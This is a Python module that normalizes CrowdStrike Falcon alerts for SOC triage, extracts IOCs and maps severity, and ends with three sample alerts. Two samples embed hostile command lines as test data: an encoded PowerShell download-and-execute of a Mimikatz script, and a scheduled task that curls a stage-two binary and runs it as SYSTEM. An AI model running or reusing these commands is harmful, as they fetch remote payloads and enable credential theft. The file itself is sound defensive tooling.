"""Data models and CrowdStrike Falcon alert/log normalizer."""
from __future__ import annotations

import hashlib
import json
import re
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from typing import Any


def utc_now() -> str:
    return datetime.now(timezone.utc).isoformat()


@dataclass
class NormalizedAlert:
    alert_id: str
    source: str = "crowdstrike_falcon"
    external_id: str = ""
    title: str = "CrowdStrike Security Alert"
    description: str = ""
    timestamp_utc: str = ""
    hostname: str = "unknown-host"
    os_platform: str = "Windows"
    username: str = "unknown"
    source_ip: str = ""
    dest_ip: str = ""
    tactic: str = ""
    technique: str = ""
    technique_id: str = ""
    raw_severity: str = "medium"
    process_name: str = ""
    parent_process: str = ""
    command_line: str = ""
    file_path: str = ""
    sha256: str = ""
    md5: str = ""
    signed_status: str = "unknown"
    iocs: list[dict[str, str]] = field(default_factory=list)
    raw_payload: dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


_IPV4_RE = re.compile(r"\b(?:(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\.){3}(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\b")
_URL_RE = re.compile(r"https?://[^\s\"'<>]{4,160}", re.IGNORECASE)
_SHA256_RE = re.compile(r"\b[a-fA-F0-9]{64}\b")


def _pick(d: dict[str, Any], *keys: str, default: Any = "") -> Any:
    for k in keys:
        cur: Any = d
        ok = True
        for part in k.split("."):
            if isinstance(cur, dict) and part in cur and cur[part] not in (None, ""):
                cur = cur[part]
            else:
                ok = False
                break
        if ok:
            return cur
    return default


def _normalize_severity(val: Any) -> str:
    if isinstance(val, (int, float)):
        if val >= 80:
            return "critical"
        if val >= 60:
            return "high"
        if val >= 35:
            return "medium"
        return "low"
    s = str(val or "medium").strip().lower()
    if s in ("critical", "crit", "5"):
        return "critical"
    if s in ("high", "4"):
        return "high"
    if s in ("medium", "med", "3"):
        return "medium"
    if s in ("low", "2", "1", "info", "informational"):
        return "low"
    return "medium"


def normalize_crowdstrike_alert(payload: dict[str, Any]) -> NormalizedAlert:
    """Normalize CrowdStrike Falcon Detection / Alert / Incident / Event Stream JSON."""
    # Support CrowdStrike Falcon v2 Alerts, legacy Detects (behaviors[]), and Event Streams (event{})
    ev = payload.get("event") if isinstance(payload.get("event"), dict) else {}
    behaviors = payload.get("behaviors") if isinstance(payload.get("behaviors"), list) else []
    beh = behaviors[0] if behaviors and isinstance(behaviors[0], dict) else {}
    device = payload.get("device") if isinstance(payload.get("device"), dict) else {}

    merged = {**ev, **beh, **payload}

    ext_id = str(
        _pick(merged, "composite_id", "detection_id", "alert_id", "id", "DetectId", "event_id")
        or ""
    ).strip()
    if not ext_id:
        digest = hashlib.sha256(json.dumps(payload, sort_keys=True, default=str).encode("utf-8")).hexdigest()[:12]
        ext_id = f"cs-{digest}"

    alert_id = f"SOC-{hashlib.sha256(f'{ext_id}:{utc_now()}'.encode()).hexdigest()[:8].upper()}"

    title = str(
        _pick(
            merged,
            "name", "display_name", "title", "scenario", "DetectName",
            "pattern_disposition_description", "tactic",
            default="CrowdStrike Falcon Security Alert",
        )
    )
    description = str(
        _pick(merged, "description", "DetectDescription", "summary", default=title)
    )
    ts = str(
        _pick(merged, "timestamp", "created_timestamp", "utc_timestamp", "ProcessStartTime", default=utc_now())
    )
    hostname = str(
        _pick(device, "hostname", "computer_name")
        or _pick(merged, "hostname", "ComputerName", "device.hostname", "host", default="unknown-host")
    )
    os_platform = str(
        _pick(device, "platform_name", "os_version")
        or _pick(merged, "platform", "os_platform", "OSVersion", default="Windows")
    )
    username = str(
        _pick(merged, "user_name", "UserName", "username", "actor_user", default="unknown")
    )
    source_ip = str(
        _pick(device, "local_ip", "external_ip")
        or _pick(merged, "local_ip", "source_ip", "LocalIP", default="")
    )
    dest_ip = str(_pick(merged, "remote_ip", "dest_ip", "RemoteAddressIP4", default=""))
    tactic = str(_pick(merged, "tactic", "Tactic", default="Execution"))
    technique = str(_pick(merged, "technique", "Technique", default=""))
    technique_id = str(_pick(merged, "technique_id", "TechniqueId", "mitre_attack_id", default=""))
    raw_sev = _normalize_severity(_pick(merged, "severity_name", "severity", "SeverityName", "Severity", default="medium"))

    process_name = str(_pick(merged, "filename", "FileName", "process_name", "ImageFileName", default=""))
    parent_process = str(
        _pick(merged, "parent_details.filename", "ParentImageFileName", "parent_process", default="")
    )
    command_line = str(_pick(merged, "cmdline", "CommandLine", "command_line", default=""))
    file_path = str(_pick(merged, "filepath", "FilePath", "file_path", default=""))
    sha256 = str(_pick(merged, "sha256", "SHA256String", default=""))
    md5 = str(_pick(merged, "md5", "MD5String", default=""))
    signed_status = str(_pick(merged, "signed_status", "signature_status", "IsSigned", default="unknown"))

    # Extract IOCs deterministically
    iocs: list[dict[str, str]] = []
    seen_iocs: set[tuple[str, str]] = set()

    def add_ioc(itype: str, val: str) -> None:
        v = val.strip()
        if v and (itype, v) not in seen_iocs:
            seen_iocs.add((itype, v))
            iocs.append({"type": itype, "value": v})

    if sha256:
        add_ioc("sha256", sha256)
    if md5:
        add_ioc("md5", md5)
    if dest_ip:
        add_ioc("ip", dest_ip)
    if file_path:
        add_ioc("file_path", file_path)
    if username and username != "unknown":
        add_ioc("user", username)

    text_blob = f"{command_line} {description}"
    for ip in _IPV4_RE.findall(text_blob):
        if not ip.startswith(("0.", "127.")):
            add_ioc("ip", ip)
    for url in _URL_RE.findall(text_blob):
        add_ioc("url", url)
    for h in _SHA256_RE.findall(text_blob):
        add_ioc("sha256", h)

    return NormalizedAlert(
        alert_id=alert_id,
        source="crowdstrike_falcon",
        external_id=ext_id,
        title=title,
        description=description,
        timestamp_utc=ts,
        hostname=hostname,
        os_platform=os_platform,
        username=username,
        source_ip=source_ip,
        dest_ip=dest_ip,
        tactic=tactic,
        technique=technique,
        technique_id=technique_id,
        raw_severity=raw_sev,
        process_name=process_name,
        parent_process=parent_process,
        command_line=command_line,
        file_path=file_path,
        sha256=sha256,
        md5=md5,
        signed_status=signed_status,
        iocs=iocs,
        raw_payload=payload,
    )


def sample_crowdstrike_alerts() -> list[dict[str, Any]]:
    """Three realistic CrowdStrike Falcon alerts covering P1/L3 TP, P2/L2 Escalation, and P4/L1 FP."""
    now = utc_now()
    return [
        {
            "composite_id": "ldt:a8f291c0d1:9900112233",
            "name": "LSASS Credential Dumping via Encoded PowerShell & Mimikatz Staging",
            "description": "CrowdStrike Falcon detected a suspicious PowerShell process spawning from wmiprvse.exe attempting to dump LSASS memory and exfiltrate credentials to external IP 185.220.101.45.",
            "timestamp": now,
            "severity": 90,
            "severity_name": "Critical",
            "tactic": "Credential Access",
            "technique": "OS Credential Dumping: LSASS Memory",
            "technique_id": "T1003.001",
            "device": {"hostname": "FIN-WKS-042", "platform_name": "Windows 11 Enterprise", "local_ip": "10.20.4.42"},
            "user_name": "CORP\\svc_backup",
            "filename": "powershell.exe",
            "parent_details": {"filename": "wmiprvse.exe"},
            "filepath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "cmdline": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALgAyADIAMAAuADEAMAAxAC4ANAA1AC8AbQBpAG0AaQAuAHAAcwAxACcAKQA=",
            "remote_ip": "185.220.101.45",
            "sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "signed_status": "unsigned_payload",
        },
        {
            "composite_id": "ldt:b7e102f4a9:9900112234",
            "name": "Suspicious Scheduled Task Creation & External C2 Beacon Attempt",
            "description": "A user-space script invoked schtasks.exe to establish SYSTEM persistence and contacted an external staging URL http://198.51.100.77:8443/stage2.bin.",
            "timestamp": now,
            "severity": 70,
            "severity_name": "High",
            "tactic": "Persistence",
            "technique": "Scheduled Task/Job: Scheduled Task",
            "technique_id": "T1053.005",
            "device": {"hostname": "APP-SRV-09", "platform_name": "Windows Server 2022", "local_ip": "10.20.8.9"},
            "user_name": "CORP\\j.miller",
            "filename": "schtasks.exe",
            "parent_details": {"filename": "cmd.exe"},
            "filepath": "C:\\Users\\Public\\updater.bat",
            "cmdline": "schtasks /create /sc minute /mo 5 /tn WinSyncUpdate /tr \"cmd /c curl http://198.51.100.77:8443/stage2.bin -o C:\\Users\\Public\\s2.exe && C:\\Users\\Public\\s2.exe\" /ru SYSTEM",
            "remote_ip": "198.51.100.77",
            "sha256": "4b56d67a52af038404b78b4bda8e984b35b5486addb447b5579118a5030d15ec",
            "signed_status": "unsigned",
        },
        {
            "composite_id": "ldt:c1d904e8b2:9900112235",
            "name": "PowerShell Execution Policy Bypass by IT Patch Management Agent",
            "description": "CrowdStrike Falcon flagged an ExecutionPolicy Bypass flag during scheduled SCCM / Intune enterprise patch verification on a managed workstation.",
            "timestamp": now,
            "severity": 30,
            "severity_name": "Low",
            "tactic": "Execution",
            "technique": "Command and Scripting Interpreter: PowerShell",
            "technique_id": "T1059.001",
            "device": {"hostname": "IT-LAPTOP-118", "platform_name": "Windows 11 Pro", "local_ip": "10.20.12.118"},
            "user_name": "NT AUTHORITY\\SYSTEM",
            "filename": "powershell.exe",
            "parent_details": {"filename": "CcmExec.exe"},
            "filepath": "C:\\Program Files\\Microsoft Configuration Manager\\Scripts\\Verify-PatchCompliance.ps1",
            "cmdline": "powershell.exe -ExecutionPolicy Bypass -File \"C:\\Program Files\\Microsoft Configuration Manager\\Scripts\\Verify-PatchCompliance.ps1\"",
            "remote_ip": "",
            "sha256": "a5c35804c26a1a598b744488a257b40d3e19abab74a278a8be8defce1d53fe83",
            "signed_status": "signed_microsoft",
        },
    ]
